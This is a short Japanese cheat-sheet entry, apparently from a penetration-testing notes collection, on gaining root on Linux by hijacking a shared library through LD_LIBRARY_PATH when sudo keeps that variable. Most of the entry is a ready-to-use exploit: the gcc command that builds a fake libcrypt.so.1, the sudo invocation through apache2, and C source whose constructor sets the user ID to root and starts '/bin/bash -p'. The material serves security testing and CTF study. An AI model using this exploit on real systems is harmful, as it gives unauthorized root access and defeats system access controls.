# LD_LIBRARY_PATH ライブラリハイジャックによる権限昇格

## Message
sudo実行が許可されているコマンドを利用した権限昇格テクニック。

`LD_LIBRARY_PATH` を任意ディレクトリに指定できる場合、共有ライブラリの constructor（`__attribute__((constructor))`）はプログラム本体より先に実行される。
これを悪用し、正規ライブラリ名（例: `libcrypt.so.1`）を偽装した悪意あるsoを読み込ませ、root権限でシェルを起動する。

前提条件:
- `sudo -l` で `env_keep+=LD_LIBRARY_PATH` が設定されている
  （通常 `env_reset` により LD_LIBRARY_PATH は除去されるため）
- 対象コマンドが該当ライブラリを動的リンクしている

## Code

```c
/*
 * 1. コンパイル
 * gcc -fPIC -shared -o ./libcrypt.so.1 ./library_path.c
 *
 * 2. LD_LIBRARY_PATH(上記のsoがあるディレクトリ)を指定して、sudoコマンド実行
 * sudo LD_LIBRARY_PATH=./ apache2
 */

#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>

#include <unistd.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

## Tag

priv, linux, sudo, LD_LIBRARY_PATH, shared-library, hijack
